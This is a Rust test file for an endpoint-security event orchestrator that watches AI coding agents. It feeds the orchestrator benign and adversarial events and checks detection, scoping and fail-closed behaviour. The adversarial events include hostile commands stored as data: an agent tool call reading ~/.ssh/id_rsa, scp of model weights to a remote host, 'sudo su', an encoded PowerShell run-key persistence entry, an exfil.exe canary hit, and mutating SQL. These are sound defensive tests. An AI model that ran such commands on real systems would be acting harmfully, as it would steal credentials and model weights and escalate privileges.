//! Black-box Acceptance, Negative-Control & Fail-Closed Tests for `OsEventOrchestrator` (R2 / M2).
//!
//! Safety: Never engages `global_host_killswitch()` or disconnects host internet.

use std::sync::{Arc, Mutex};

use agent_octopus::security::active_sockets::{
    scan_sockets_for_lateral_movement, OsQueryProcessSocketRow,
};
use agent_octopus::security::agent_hooks::{
    clear_interception_events, record_interception_event, AgentInterceptionEvent, GLOBAL_CORRELATOR,
};
use agent_octopus::security::artemis_dfir::{
    record_persistence_findings, PersistenceArtifactFinding,
};
use agent_octopus::security::circumvention::DynamicDenialSignal;
use agent_octopus::security::dlp_lineage::{
    ArtifactKey, ClassificationLattice, DlpLineageEngine, PolicyLattice, ProcessInstanceKey,
};
use agent_octopus::security::exec_sensor::{
    clear_exec_events, global_exec_guard, record_exec_event, ExecEvent,
};
use agent_octopus::security::file_lineage::{FileLineageTracker, NonEgressableArtifactKind};
use agent_octopus::security::graduated_killswitch::GraduatedKillLevel;
use agent_octopus::security::host_network_isolation::{
    global_host_killswitch, global_lateral_movement_blocker,
};
use agent_octopus::security::observation_bus::{SignalKind, SignalSource};
use agent_octopus::security::os_event_orchestrator::{
    OsEventOrchestrator, OsEventOrchestratorConfig, OsEventOrchestratorDeps,
    MAX_WATCHED_OSQUERY_IDS,
};
use agent_octopus::security::persistence_watchdog::{
    PersistenceEntry, PersistenceSurfaceKind, PersistenceWatchdog,
};
use agent_octopus::security::semantic_command::PrivilegeEquivalenceClass;
use agent_octopus::security::semantic_dlp::{
    record_semantic_dlp_event, SemanticDlpRecord, SemanticEntityKind,
};
use agent_octopus::security::siquery::{
    compute_domain_entropy, is_dga_domain, is_domain_non_allowlisted, record_live_dns_event,
    record_live_file_event, record_live_process_event, record_live_socket_event,
    wire_default_lineage_hooks, DnsEventRecord, FileEventRecord, ProcessEventRecord,
    SocketEventRecord, LINEAGE_FILE_EVENTS_HOOK, LINEAGE_OPEN_FILES_HOOK, LIVE_DNS_EVENTS,
    LIVE_FILE_EVENTS, LIVE_PROCESS_EVENTS, LIVE_SOCKET_EVENTS,
};
use agent_octopus::web::api::{
    handle_orchestrator_tick, handle_siquery_events, handle_siquery_protect_sweep,
    handle_siquery_query, WebState,
};
use agent_octopus::web::static_files::INDEX_HTML;

static ORCH_TEST_MUTEX: Mutex<()> = Mutex::new(());

fn clear_global_event_rings() {
    LIVE_FILE_EVENTS.write().clear();
    LIVE_DNS_EVENTS.write().clear();
    LIVE_PROCESS_EVENTS.write().clear();
    LIVE_SOCKET_EVENTS.write().clear();
    clear_exec_events();
    clear_interception_events();
    GLOBAL_CORRELATOR.clear();
    record_persistence_findings(&[]);
}

fn isolated_deps_with_allowlist() -> OsEventOrchestratorDeps {
    let state = WebState::default().with_isolated_anti_replicator_guards();
    {
        let mut domains = state.allowed_domains.write().unwrap();
        if !domains.iter().any(|d| d == "api.github.com") {
            domains.push("api.github.com".to_string());
        }
    }
    state.orchestrator_deps()
}

#[test]
fn test_orchestrator_benign_negative_controls_watched_without_false_quarantine() {
    let _guard = ORCH_TEST_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    clear_global_event_rings();

    let deps = isolated_deps_with_allowlist();
    {
        let mut coord = deps.adaptive_coordinator.lock().unwrap();
        let _ = coord.evaluate_turn(
            "benign_session",
            Some("healthy status"),
            1_760_000_000,
            None,
        );
        let _ = coord.evaluate_turn("unrelated_worker", Some("all good"), 1_760_000_000, None);
    }

    // Seed benign events across process, socket, DNS, file, interception, circumvention, and DLP rings
    record_exec_event(ExecEvent::new_start(
        88001,
        1,
        r"C:\tools\cargo.exe".to_string(),
        "cargo --version".to_string(),
        Some(1000),
        Some(1000),
    ));
    record_live_process_event(ProcessEventRecord {
        osquery_id: String::new(),
        event_id: "benign-proc-88001".to_string(),
        action: "SPAWN".to_string(),
        pid: 88001,
        ppid: 1,
        name: "cargo.exe".to_string(),
        path: r"C:\tools\cargo.exe".to_string(),
        cmdline: "cargo --version".to_string(),
        uid: 1000,
        exit_code: None,
        timestamp_ns: 1_760_000_000_000_000_000,
    });
    record_live_socket_event(SocketEventRecord {
        osquery_id: String::new(),
        event_id: "benign-sock-88001".to_string(),
        action: "OUTBOUND_NEW".to_string(),
        pid: 88001,
        process_name: "cargo.exe".to_string(),
        image_path: r"C:\tools\cargo.exe".to_string(),
        local_port: 54123,
        remote_address: "142.250.190.78".to_string(),
        remote_port: 443,
        direction: "OUTGOING".to_string(),
        state: "ESTABLISHED".to_string(),
        alert_reason: String::new(),
        timestamp_unix: 1_760_000_000,
    });
    record_live_dns_event(DnsEventRecord {
        osquery_id: String::new(),
        event_id: "benign-dns-88001".to_string(),
        domain: "api.github.com".to_string(),
        record_type: "A".to_string(),
        resolved_data: "140.82.113.6".to_string(),
        ttl: 60,
        flags: 0,
        action: "NEW_DOMAIN".to_string(),
        shannon_entropy: compute_domain_entropy("api.github.com"),
        is_dga_suspect: false,
        is_non_allowlisted: false,
        timestamp_unix: 1_760_000_000,
    });
    record_live_file_event(FileEventRecord {
        osquery_id: String::new(),
        target_path: r"C:\workspace\README.md".to_string(),
        action: "READ_ALLOWED".to_string(),
        pid: 88001,
        process_name: "cargo.exe".to_string(),
        sha256: "benignsha256".to_string(),
        time: 1_760_000_000,
    });
    record_interception_event(AgentInterceptionEvent {
        event_id: "benign-int-88001".to_string(),
        timestamp_utc: "2026-12-20T01:00:00Z".to_string(),
        agent: "cursor".to_string(),
        event_type: "PreToolUse".to_string(),
        tool_name: Some("read_file".to_string()),
        command: None,
        file_path: Some("README.md".to_string()),
        session_id: Some("benign_session".to_string()),
        allowed: true,
        rationale: "Allowed workspace read".to_string(),
        denied_by_layer: None,
        duration_us: 12,
    });
    GLOBAL_CORRELATOR.record_denial(DynamicDenialSignal::new(
        "benign-circ-88001",
        "benign_session",
        Some(1),
        88001,
        "cargo --version",
        PrivilegeEquivalenceClass::UnprivilegedStandard,
        Some(0),
        false,
        None,
        std::time::Instant::now(),
    ));
    record_semantic_dlp_event(SemanticDlpRecord {
        event_id: "benign-dlp-88001".to_string(),
        timestamp_utc: "2026-12-20T01:00:00Z".to_string(),
        kind: SemanticEntityKind::PersonName,
        classification: ClassificationLattice::Public,
        policy: PolicyLattice::Monitor,
        snippet: "public documentation".to_string(),
        confidence: 0.4,
        source_label: "benign_docs".to_string(),
    });

    assert!(!is_dga_domain("api.github.com"));
    assert!(!is_domain_non_allowlisted(
        "api.github.com",
        &["api.github.com".to_string()]
    ));

    let orch = OsEventOrchestrator::new(OsEventOrchestratorConfig {
        tick_budget_ms: 60_000,
        ..Default::default()
    });
    let r1 = orch.tick_once_at(&deps, 1_760_000_000);
    let r2 = orch.tick_once_at(&deps, 1_760_000_005);

    assert!(r1.global_host_killswitch_untouched);
    assert!(r2.global_host_killswitch_untouched);
    assert!(!global_host_killswitch().status().isolated);

    let status = orch.status();
    assert!(status.watched_osquery_ids_count > 0);
    assert!(status.watched_osquery_ids_count <= MAX_WATCHED_OSQUERY_IDS);
    assert!(status.total_events_watched > 0);
    assert!(!status.watched_tables.is_empty());
    for expected_tbl in [
        "process_events",
        "exec_events",
        "socket_events",
        "dns_events",
        "file_events",
        "agent_interceptions",
        "circumvention_events",
        "dlp_semantic_events",
    ] {
        assert!(
            status.watched_tables.contains(&expected_tbl.to_string()),
            "Expected `{expected_tbl}` in watched_tables: {:?}",
            status.watched_tables
        );
    }

    let coord = deps.adaptive_coordinator.lock().unwrap();
    for subj in [
        "benign_session",
        "unrelated_worker",
        "agent:benign_session",
        "proc:88001:cargo.exe",
        "dns:api.github.com",
        "dlp:benign_docs",
    ] {
        assert_eq!(
            coord.kill_registry().subject_level(subj),
            GraduatedKillLevel::Normal,
            "Benign subject `{subj}` must remain Normal"
        );
        assert!(
            coord.bus().signals_for_subject(subj).is_empty(),
            "Benign subject `{subj}` must not emit anomaly signals"
        );
        assert!(
            !coord.bus().quarantine_latched_subjects().contains(subj),
            "ObservationBus must not quarantine benign subject `{subj}`"
        );
    }
}

#[test]
fn test_orchestrator_adversarial_detections_strict_per_subject_scoping_and_provenance() {
    let _guard = ORCH_TEST_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    clear_global_event_rings();

    let deps = isolated_deps_with_allowlist();
    {
        let mut coord = deps.adaptive_coordinator.lock().unwrap();
        let _ = coord.evaluate_turn("benign_session", Some("clean session"), 1_760_000_100, None);
    }

    let orch = OsEventOrchestrator::new(OsEventOrchestratorConfig {
        tick_budget_ms: 60_000,
        ..Default::default()
    });
    // Tick 1: clean baseline
    let _ = orch.tick_once_at(&deps, 1_760_000_100);

    // Tick 2: inject adversarial events across ExecSensor, AgentInterceptions, Circumvention,
    // SemanticDLP, FileLineage canary, and Artemis persistence
    record_exec_event(ExecEvent::new_start(
        77001,
        100,
        "scp.exe".to_string(),
        "scp model.gguf user@10.0.0.5:/tmp/".to_string(),
        None,
        None,
    ));
    record_interception_event(AgentInterceptionEvent {
        event_id: "adv-int-deny-1".to_string(),
        timestamp_utc: "2026-12-20T01:05:00Z".to_string(),
        agent: "cursor".to_string(),
        event_type: "PreToolUse".to_string(),
        tool_name: Some("bash".to_string()),
        command: Some("cat ~/.ssh/id_rsa".to_string()),
        file_path: None,
        session_id: Some("rogue_agent_m4".to_string()),
        allowed: false,
        rationale: "Denied SSH credential read".to_string(),
        denied_by_layer: Some("cedar_gate".to_string()),
        duration_us: 18,
    });
    GLOBAL_CORRELATOR.record_denial(DynamicDenialSignal::new(
        "adv-circ-deny-1",
        "rogue_agent_m4",
        Some(10),
        77002,
        "sudo su",
        PrivilegeEquivalenceClass::RootOrAdminElevation,
        Some(1),
        true,
        Some("permission denied".to_string()),
        std::time::Instant::now(),
    ));
    record_semantic_dlp_event(SemanticDlpRecord {
        event_id: "adv-dlp-block-1".to_string(),
        timestamp_utc: "2026-12-20T01:05:00Z".to_string(),
        kind: SemanticEntityKind::SecretKey,
        classification: ClassificationLattice::CrownJewel,
        policy: PolicyLattice::Quarantine,
        snippet: "sk-live-redacted".to_string(),
        confidence: 0.99,
        source_label: "rogue_dlp_m4".to_string(),
    });
    record_live_file_event(FileEventRecord {
        osquery_id: String::new(),
        target_path: r"C:\weights\canary_model.gguf".to_string(),
        action: "CANARY_TRAP_HIT".to_string(),
        pid: 77003,
        process_name: "exfil.exe".to_string(),
        sha256: "badc0ffe".to_string(),
        time: 1_760_000_105,
    });
    record_persistence_findings(&[PersistenceArtifactFinding {
        os_family: "windows".to_string(),
        category: "run_key".to_string(),
        name: "evil_persist_m4".to_string(),
        command_or_path: "powershell -enc ZQBjAGgAbwA=".to_string(),
        suspicious: true,
        reason: "Encoded PowerShell persistence".to_string(),
        sha256: None,
    }]);

    // Also verify DGA detection, RFC1918 lateral socket blocker, and PersistenceWatchdog drift primitives
    assert!(is_dga_domain("xk9q2m8z7p4v1w3n.top"));
    let lateral = scan_sockets_for_lateral_movement(
        &[OsQueryProcessSocketRow {
            pid: 77004,
            parent_pid: 1,
            process_name: "python.exe".to_string(),
            image_path: r"C:\Python312\python.exe".to_string(),
            command_line: "python.exe pivot.py".to_string(),
            local_port: 52001,
            remote_address: "192.168.1.44".to_string(),
            remote_port: 5555,
            direction: "OUTGOING".to_string(),
            state: "SYN_SENT".to_string(),
        }],
        deps.lateral_blocker(),
        None,
    );
    assert_eq!(lateral.len(), 1);
    assert!(!lateral[0].allowed);

    let pw = PersistenceWatchdog::new();
    let _ = pw.diff_entries(&[]);
    let pw_drift = pw.diff_entries(&[PersistenceEntry::new(
        PersistenceSurfaceKind::WindowsRunKey,
        "evil_run",
        r"HKCU\Run",
        "powershell -enc ZQBjAGgAbwA=",
    )]);
    assert_eq!(pw_drift.added_count, 1);

    let r2 = orch.tick_once_at(&deps, 1_760_000_105);
    assert!(r2.signals_emitted >= 6);
    assert!(r2.global_host_killswitch_untouched);
    assert!(!global_host_killswitch().status().isolated);

    for expected_subject in [
        "proc:77001:scp.exe",
        "agent:rogue_agent_m4",
        "proc:77002:sudo",
        "dlp:rogue_dlp_m4",
        "proc:77003:exfil.exe",
        "persist:evil_persist_m4",
    ] {
        assert!(
            r2.subjects_escalated
                .contains(&expected_subject.to_string()),
            "Expected subject `{expected_subject}` to be escalated, got {:?}",
            r2.subjects_escalated
        );
    }

    let coord = deps.adaptive_coordinator.lock().unwrap();
    // Strict scoping: benign_session MUST stay Normal!
    assert_eq!(
        coord.kill_registry().subject_level("benign_session"),
        GraduatedKillLevel::Normal,
        "Unrelated benign_session must remain Normal during adversarial escalations"
    );
    for expected_subject in [
        "proc:77001:scp.exe",
        "agent:rogue_agent_m4",
        "proc:77002:sudo",
        "dlp:rogue_dlp_m4",
        "proc:77003:exfil.exe",
        "persist:evil_persist_m4",
    ] {
        assert!(
            coord.kill_registry().subject_level(expected_subject) > GraduatedKillLevel::Normal,
            "Offending subject `{expected_subject}` must be escalated above Normal"
        );
        let sigs = coord.bus().signals_for_subject(expected_subject);
        assert!(
            !sigs.is_empty(),
            "Expected ObservationSignals for `{expected_subject}`"
        );
        for sig in sigs {
            assert!(
                sig.summary.contains("osquery_id=") && sig.summary.contains("osquery_table="),
                "Signal for `{expected_subject}` missing osquery_id/osquery_table provenance: {}",
                sig.summary
            );
        }
    }
}

#[test]
fn test_orchestrator_fail_closed_clock_regression_without_global_killswitch() {
    let _guard = ORCH_TEST_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    clear_global_event_rings();

    let deps = isolated_deps_with_allowlist();
    {
        let mut coord = deps.adaptive_coordinator.lock().unwrap();
        let _ = coord.evaluate_turn("benign_session", Some("healthy"), 1_760_000_200, None);
    }

    let orch = OsEventOrchestrator::new(OsEventOrchestratorConfig {
        tick_budget_ms: 60_000,
        ..Default::default()
    });
    let r1 = orch.tick_once_at(&deps, 1_760_000_200);
    assert!(!r1.clock_regressed);

    // Regress wall clock backward -> must fail closed with IntegrityTamper on os_collector:clock
    let r2 = orch.tick_once_at(&deps, 1_760_000_150);
    assert!(r2.clock_regressed);
    assert_eq!(r2.signals_emitted, 1);
    assert_eq!(
        r2.subjects_escalated,
        vec!["os_collector:clock".to_string()]
    );
    assert!(r2.degraded_collectors.contains(&"os_clock".to_string()));
    assert!(r2.global_host_killswitch_untouched);
    assert!(!global_host_killswitch().status().isolated);

    let status = orch.status();
    assert!(status.clock_regression_detected);
    assert!(status.total_collector_errors >= 1);
    assert!(status.global_host_killswitch_untouched);

    let coord = deps.adaptive_coordinator.lock().unwrap();
    assert_eq!(
        coord.kill_registry().subject_level("os_collector:clock"),
        GraduatedKillLevel::Quarantine
    );
    assert_eq!(
        coord.kill_registry().subject_level("benign_session"),
        GraduatedKillLevel::Normal
    );
    let clock_sigs = coord.bus().signals_for_subject("os_collector:clock");
    assert!(!clock_sigs.is_empty());
    assert!(clock_sigs.iter().any(|s| {
        s.source == SignalSource::OsEventOrchestrator
            && s.kind == SignalKind::IntegrityTamper
            && s.summary.contains("osquery_id=")
            && s.summary.contains("osquery_table=collector_health")
    }));
}

#[test]
fn test_orchestrator_concurrent_tick_in_flight_and_watcher_ttl_over_20s() {
    let _guard = ORCH_TEST_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    clear_global_event_rings();

    let deps = Arc::new(isolated_deps_with_allowlist());
    let orch = Arc::new(OsEventOrchestrator::new(OsEventOrchestratorConfig {
        poll_interval_secs: 30,
        tick_budget_ms: 60_000,
        ..Default::default()
    }));

    // Baseline tick at t0
    let t0 = 1_760_001_000u64;
    let r1 = orch.tick_once_at(&deps, t0);
    assert_eq!(r1.tick_id, 1);
    assert!(r1.global_host_killswitch_untouched);

    // Concurrent ticks must serialize safely via `tick_in_flight` without panicking or deadlocking
    // (use the same wall-clock timestamp so thread scheduling order never simulates clock regression).
    std::thread::scope(|scope| {
        for _ in 0..4 {
            let orch_c = Arc::clone(&orch);
            let deps_c = Arc::clone(&deps);
            scope.spawn(move || {
                let rep = orch_c.tick_once_at(&deps_c, t0 + 1);
                assert!(rep.global_host_killswitch_untouched);
            });
        }
    });

    // WatcherRegistration TTL must be >= 3 * poll_interval_secs (90s), not 60s
    let coord = deps.adaptive_coordinator.lock().unwrap();
    let mw = coord.bus().evaluate_mutual_watch(t0 + 80);
    assert!(
        mw.stale_or_missing_watchers
            .iter()
            .all(|w| w.source != SignalSource::OsEventOrchestrator),
        "OsEventOrchestrator watcher must remain healthy at +80s when poll_interval_secs=30 (TTL=90s): {:?}",
        mw.stale_or_missing_watchers
    );
    assert!(!global_host_killswitch().status().isolated);
}

#[test]
fn test_lineage_and_persistence_concurrent_hooks_no_deadlock() {
    let _guard = ORCH_TEST_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    clear_global_event_rings();

    let fl = Arc::new(FileLineageTracker::default());
    let dlp = Arc::new(DlpLineageEngine::new());
    let pw = Arc::new(PersistenceWatchdog::new());
    wire_default_lineage_hooks(Arc::clone(&fl), Arc::clone(&dlp), Arc::clone(&pw));
    let _ = pw.diff_entries(&[]);

    std::thread::scope(|scope| {
        let fl_w = Arc::clone(&fl);
        let dlp_w = Arc::clone(&dlp);
        let pw_w = Arc::clone(&pw);
        scope.spawn(move || {
            for i in 0..32u32 {
                let path = format!("C:/workspace/tmp_model_{i}.gguf");
                fl_w.record_file_ingest(&path, b"weights", "worker", "local", false);
                fl_w.tag_non_egressable(
                    &path,
                    NonEgressableArtifactKind::ModelWeights,
                    Some(b"weights"),
                );
                if let Some((art_key, _)) = dlp_w.tag_non_egressable_path(&path, "deadbeef") {
                    let proc_key = ProcessInstanceKey::new(9000 + i, 12345);
                    let _ = dlp_w.propagate_read(proc_key, art_key);
                    let out_art = ArtifactKey::from_synthetic_path(&format!("C:/out/copy_{i}.bin"));
                    let _ = dlp_w.propagate_write(proc_key, out_art, Some("copy"));
                }
                let _ = pw_w.diff_entries(&[PersistenceEntry::new(
                    PersistenceSurfaceKind::WindowsRunKey,
                    format!("entry_{i}"),
                    r"HKCU\Run",
                    r"C:\tools\benign.exe",
                )]);
            }
        });

        scope.spawn(|| {
            for _ in 0..32 {
                let file_events = {
                    let guard = LINEAGE_FILE_EVENTS_HOOK.read();
                    guard.as_ref().map(|h| h()).unwrap_or_default()
                };
                for ev in file_events {
                    assert!(
                        ev.osquery_id.starts_with("osq_file_events_"),
                        "Expected deterministic file_events osquery_id, got '{}'",
                        ev.osquery_id
                    );
                }
                let _open_files = {
                    let guard = LINEAGE_OPEN_FILES_HOOK.read();
                    guard.as_ref().map(|h| h()).unwrap_or_default()
                };
            }
        });
    });
}

#[test]
fn test_web_api_siquery_events_and_query_boundary_validation() {
    let _guard = ORCH_TEST_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    let state = WebState::default().with_isolated_anti_replicator_guards();

    // 1. /api/siquery/events limit=0 -> clamped to 1
    let (st0, body0) = handle_siquery_events(&state, "stream=dns&limit=0", None, 5050);
    assert_eq!(st0, "200 OK");
    let v0: serde_json::Value = serde_json::from_str(&body0).expect("valid json");
    assert_eq!(v0["stream"], "dns");
    assert_eq!(v0["limit"], 1);

    // 2. /api/siquery/events limit=999999 & unknown stream=bogus -> clamped to 500, falls back to "all"
    let (st_big, body_big) =
        handle_siquery_events(&state, "stream=bogus_stream&limit=999999", None, 5050);
    assert_eq!(st_big, "200 OK");
    let v_big: serde_json::Value = serde_json::from_str(&body_big).expect("valid json");
    assert_eq!(v_big["stream"], "all");
    assert_eq!(v_big["limit"], 500);

    // 3. /api/siquery/query malformed JSON -> 400 INVALID_JSON
    let (st_bad_json, body_bad_json) = handle_siquery_query(&state, "{not-json", None, 5050);
    assert_eq!(st_bad_json, "400 Bad Request");
    let v_bad: serde_json::Value = serde_json::from_str(&body_bad_json).expect("valid json");
    assert_eq!(v_bad["code"], "INVALID_JSON");

    // 4. /api/siquery/query mutating SQL -> 400 QUERY_EXECUTION_ERROR
    for sql in [
        "INSERT INTO processes VALUES (1,0,'x','','',0,0)",
        "PRAGMA writable_schema(1)",
        "/* c */ DROP TABLE processes",
    ] {
        let payload = serde_json::json!({ "query": sql }).to_string();
        let (st_mut, body_mut) = handle_siquery_query(&state, &payload, None, 5050);
        assert_eq!(st_mut, "400 Bad Request", "SQL `{sql}` must be rejected");
        let v_mut: serde_json::Value = serde_json::from_str(&body_mut).expect("valid json");
        assert_eq!(v_mut["code"], "QUERY_EXECUTION_ERROR");
    }

    // 5. /api/siquery/query spoofed/unverifiable caller_pid -> 403 Forbidden
    let peer: std::net::SocketAddr = "127.0.0.1:59999".parse().unwrap();
    let spoof_payload = serde_json::json!({
        "query": "SELECT name FROM sqlite_master LIMIT 1",
        "caller_pid": 999_999u32
    })
    .to_string();
    let (st_spoof, body_spoof) = handle_siquery_query(&state, &spoof_payload, Some(peer), 5050);
    assert_eq!(st_spoof, "403 Forbidden");
    let v_spoof: serde_json::Value = serde_json::from_str(&body_spoof).expect("valid json");
    assert!(
        matches!(
            v_spoof["code"].as_str(),
            Some("CALLER_PID_SPOOF_DETECTED" | "PEER_PID_VERIFICATION_FAILED")
        ),
        "Unexpected spoof rejection code: {}",
        v_spoof["code"]
    );
}

#[test]
fn test_web_state_orchestrator_deps_singleton_and_isolation() {
    let _guard = ORCH_TEST_MUTEX.lock().unwrap_or_else(|e| e.into_inner());

    let default_state = WebState::default();
    let default_deps = default_state.orchestrator_deps();
    assert!(
        std::ptr::eq(
            default_deps.exec_guard() as *const _,
            global_exec_guard() as *const _
        ),
        "Default WebState::orchestrator_deps() must bind to global_exec_guard()"
    );
    assert!(
        std::ptr::eq(
            default_deps.lateral_blocker() as *const _,
            global_lateral_movement_blocker() as *const _
        ),
        "Default WebState::orchestrator_deps() must bind to global_lateral_movement_blocker()"
    );

    let isolated_state = WebState::default().with_isolated_anti_replicator_guards();
    let isolated_deps = isolated_state.orchestrator_deps();
    assert!(
        !std::ptr::eq(
            isolated_deps.exec_guard() as *const _,
            global_exec_guard() as *const _
        ),
        "Isolated WebState::orchestrator_deps() must not point to global_exec_guard()"
    );
    assert!(
        !std::ptr::eq(
            isolated_deps.lateral_blocker() as *const _,
            global_lateral_movement_blocker() as *const _
        ),
        "Isolated WebState::orchestrator_deps() must not point to global_lateral_movement_blocker()"
    );
}

#[test]
fn test_retained_snapshot_non_reemission_after_watched_fifo_eviction() {
    let _guard = ORCH_TEST_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
    clear_global_event_rings();

    let deps = isolated_deps_with_allowlist();
    let orch = OsEventOrchestrator::new(OsEventOrchestratorConfig {
        tick_budget_ms: 60_000,
        ..Default::default()
    });

    // Tick 1: retain a denied agent_interceptions entry in global snapshot
    record_interception_event(AgentInterceptionEvent {
        event_id: "int-evict-guard-1".to_string(),
        timestamp_utc: "2026-12-20T04:00:00Z".to_string(),
        agent: "cursor".to_string(),
        event_type: "PreToolUse".to_string(),
        tool_name: Some("bash".to_string()),
        command: Some("cat ~/.ssh/id_rsa".to_string()),
        file_path: None,
        session_id: Some("retained_actor_evict".to_string()),
        allowed: false,
        rationale: "Denied once".to_string(),
        denied_by_layer: Some("cedar_gate".to_string()),
        duration_us: 10,
    });

    let t0 = 1_760_002_000u64;
    let r1 = orch.tick_once_at(&deps, t0);
    assert!(r1.global_host_killswitch_untouched);
    {
        let coord = deps.adaptive_coordinator.lock().unwrap();
        assert_eq!(
            coord
                .bus()
                .signals_for_subject("agent:retained_actor_evict")
                .len(),
            1,
            "Retained denied interception must emit exactly 1 signal on initial watch"
        );
    }

    // Flood > MAX_WATCHED_OSQUERY_IDS (8192) unique benign osquery_ids across 4 ticks
    // (2560 unique IDs per tick = 10,240 total) while retaining `int-evict-guard-1`.
    for round in 0..4u64 {
        LIVE_DNS_EVENTS.write().clear();
        LIVE_PROCESS_EVENTS.write().clear();
        LIVE_SOCKET_EVENTS.write().clear();
        LIVE_FILE_EVENTS.write().clear();

        let base = round * 1000;
        for i in 0..512u64 {
            let idx = base + i;
            record_live_dns_event(DnsEventRecord {
                osquery_id: String::new(),
                event_id: format!("flood-dns-{idx}"),
                domain: "api.github.com".to_string(),
                record_type: "A".to_string(),
                resolved_data: "140.82.113.6".to_string(),
                ttl: 60,
                flags: 0,
                action: "NEW_DOMAIN".to_string(),
                shannon_entropy: compute_domain_entropy("api.github.com"),
                is_dga_suspect: false,
                is_non_allowlisted: false,
                timestamp_unix: (t0 + round + 1) as i64,
            });
            record_live_process_event(ProcessEventRecord {
                osquery_id: String::new(),
                event_id: format!("flood-proc-{idx}"),
                action: "SPAWN".to_string(),
                pid: 90_000 + idx as i64,
                ppid: 1,
                name: "cargo.exe".to_string(),
                path: r"C:\tools\cargo.exe".to_string(),
                cmdline: format!("cargo check --id {idx}"),
                uid: 1000,
                exit_code: None,
                timestamp_ns: ((t0 + round + 1) as i64) * 1_000_000_000 + idx as i64,
            });
            record_live_socket_event(SocketEventRecord {
                osquery_id: String::new(),
                event_id: format!("flood-sock-{idx}"),
                action: "OUTBOUND_NEW".to_string(),
                pid: 90_000 + idx as i64,
                process_name: "cargo.exe".to_string(),
                image_path: r"C:\tools\cargo.exe".to_string(),
                local_port: 40_000 + (i as i64),
                remote_address: "140.82.113.6".to_string(),
                remote_port: 443,
                direction: "OUTGOING".to_string(),
                state: "ESTABLISHED".to_string(),
                alert_reason: String::new(),
                timestamp_unix: (t0 + round + 1) as i64,
            });
        }
        for i in 0..1024u64 {
            let idx = base + i;
            record_live_file_event(FileEventRecord {
                osquery_id: String::new(),
                target_path: format!(r"C:\workspace\benign_{idx}.rs"),
                action: "READ_ALLOWED".to_string(),
                pid: 88001,
                process_name: "cargo.exe".to_string(),
                sha256: format!("sha_{idx}"),
                time: (t0 + round + 1) as i64,
            });
        }

        let _ = orch.tick_once_at(&deps, t0 + (round + 1) * 5);
    }

    let status = orch.status();
    assert_eq!(status.watched_osquery_ids_count, MAX_WATCHED_OSQUERY_IDS);
    assert!(status.total_events_watched > MAX_WATCHED_OSQUERY_IDS as u64);

    // Run one more tick with `int-evict-guard-1` still retained after FIFO eviction
    let r_after = orch.tick_once_at(&deps, t0 + 25);
    assert!(r_after.global_host_killswitch_untouched);
    assert!(
        !r_after
            .subjects_escalated
            .contains(&"agent:retained_actor_evict".to_string()),
        "Evicted retained interception must not re-escalate"
    );
    let coord = deps.adaptive_coordinator.lock().unwrap();
    assert_eq!(
        coord.bus().signals_for_subject("agent:retained_actor_evict").len(),
        1,
        "Retained agent_interceptions entry must not re-emit after MAX_WATCHED_OSQUERY_IDS FIFO eviction"
    );
}

#[tokio::test]
async fn test_orchestrator_tick_and_protect_sweep_json_boundary() {
    let state = {
        let _guard = ORCH_TEST_MUTEX.lock().unwrap_or_else(|e| e.into_inner());
        Arc::new(WebState::default().with_isolated_anti_replicator_guards())
    };

    for bad_body in ["{bad", r#"{"caller_pid": 99999999999}"#] {
        let (st_tick, body_tick) = handle_orchestrator_tick(&state, bad_body, None, 5050).await;
        assert_eq!(
            st_tick, "400 Bad Request",
            "/api/orchestrator/tick must reject `{bad_body}`"
        );
        let v_tick: serde_json::Value = serde_json::from_str(&body_tick).expect("valid json");
        assert_eq!(v_tick["code"], "INVALID_JSON");

        let (st_sweep, body_sweep) = handle_siquery_protect_sweep(&state, bad_body, None, 5050);
        assert_eq!(
            st_sweep, "400 Bad Request",
            "/api/siquery/protect-sweep must reject `{bad_body}`"
        );
        let v_sweep: serde_json::Value = serde_json::from_str(&body_sweep).expect("valid json");
        assert_eq!(v_sweep["code"], "INVALID_JSON");
    }

    for ok_body in ["", "   ", "{}"] {
        let (st_tick, body_tick) = handle_orchestrator_tick(&state, ok_body, None, 5050).await;
        assert_eq!(
            st_tick, "200 OK",
            "/api/orchestrator/tick must accept `{ok_body}`"
        );
        let v_tick: serde_json::Value = serde_json::from_str(&body_tick).expect("valid json");
        assert_eq!(v_tick["status"], "success");

        let (st_sweep, body_sweep) = handle_siquery_protect_sweep(&state, ok_body, None, 5050);
        assert_eq!(
            st_sweep, "200 OK",
            "/api/siquery/protect-sweep must accept `{ok_body}`"
        );
        let v_sweep: serde_json::Value = serde_json::from_str(&body_sweep).expect("valid json");
        assert_eq!(v_sweep["status"], "success");
    }
}

#[test]
fn test_web_ui_render_runtime_activity_table_uses_safe_dom_apis() {
    let start = INDEX_HTML
        .find("function renderRuntimeActivityTable(events)")
        .expect("renderRuntimeActivityTable must exist in INDEX_HTML");
    let rest = &INDEX_HTML[start..];
    let end = rest
        .find("function filterRuntimeActivityTable()")
        .expect("filterRuntimeActivityTable must follow renderRuntimeActivityTable");
    let fn_body = &rest[..end];

    assert!(
        !fn_body.contains("innerHTML"),
        "renderRuntimeActivityTable must not use innerHTML"
    );
    assert!(
        !fn_body.contains("onclick="),
        "renderRuntimeActivityTable must not use inline onclick="
    );
    assert!(
        fn_body.contains("document.createElement"),
        "renderRuntimeActivityTable must construct DOM nodes via document.createElement"
    );
    assert!(
        fn_body.contains("addEventListener('click'"),
        "renderRuntimeActivityTable must attach click handlers via addEventListener"
    );
    assert!(
        fn_body.contains(".textContent"),
        "renderRuntimeActivityTable must assign untrusted text via .textContent"
    );
}
